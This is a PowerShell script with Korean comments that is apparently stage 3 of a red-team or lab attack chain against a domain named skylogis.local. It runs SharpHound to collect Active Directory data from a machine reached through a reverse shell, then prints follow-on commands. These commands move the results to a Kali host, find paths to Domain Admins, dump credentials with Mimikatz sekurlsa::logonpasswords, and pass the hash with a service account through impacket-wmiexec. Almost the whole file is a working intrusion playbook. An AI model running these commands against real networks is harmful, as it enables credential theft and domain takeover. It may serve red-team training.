# ============================================================
# 3단계 — SharpHound AD 수집 (A3-01)
# ============================================================
# SKY-PC01 에서 실행 (도메인 사용자 세션)
# 2단계 리버스셸 또는 대화형 세션에서 실행.
#
# 사전 준비: SharpHound.exe 를 SKY-PC01로 전송
#   (Kali tools/SharpHound.exe → 리버스셸 경유 또는 SMB)
# ============================================================

Write-Host "=============================================="
Write-Host " 3단계: SharpHound AD 수집"
Write-Host "=============================================="

$OutDir = "C:\Users\Public\BloodHound"
New-Item -ItemType Directory -Path $OutDir -Force | Out-Null

# SharpHound 실행 (-c All: 모든 수집 방법)
Write-Host ""
Write-Host "[A3-01] SharpHound 수집 시작..."
& "$PSScriptRoot\SharpHound.exe" -c All --outputdirectory $OutDir

Write-Host ""
Write-Host " 수집 완료. ZIP 파일:"
Get-ChildItem $OutDir -Filter "*.zip" | ForEach-Object {
    Write-Host "   $($_.FullName)  ($([math]::Round($_.Length/1KB, 1)) KB)"
}

Write-Host ""
Write-Host "── 다음 ──"
Write-Host " 1. ZIP을 Kali로 전송 (리버스셸 base64 또는 SMB)"
Write-Host " 2. Kali BloodHound에 임포트:"
Write-Host "    sudo neo4j start"
Write-Host "    bloodhound  (GUI에서 Upload Data)"
Write-Host " 3. 쿼리: Shortest Path to Domain Admins, Kerberoastable Users"
Write-Host ""
Write-Host " Mimikatz (A3-05):"
Write-Host "   # EMP-011로 runas (GG_ITOps → 로컬 Administrators D-35)"
Write-Host "   runas /user:SKYLOGIS\EMP-011 cmd.exe"
Write-Host "   # (비밀번호: <accounts-registry.md §1.2: EMP-011>)"
Write-Host "   # 관리자 CMD에서:"
Write-Host "   mimikatz.exe"
Write-Host "   privilege::debug"
Write-Host "   sekurlsa::logonpasswords"
Write-Host ""
Write-Host " Pass-the-Hash (A3-06):"
Write-Host "   sekurlsa::pth /user:svc_backup /domain:skylogis.local /ntlm:<hash>"
Write-Host "   # 또는 Kali Impacket:"
Write-Host "   # impacket-wmiexec -hashes :<hash> skylogis.local/svc_backup@10.20.30.10"
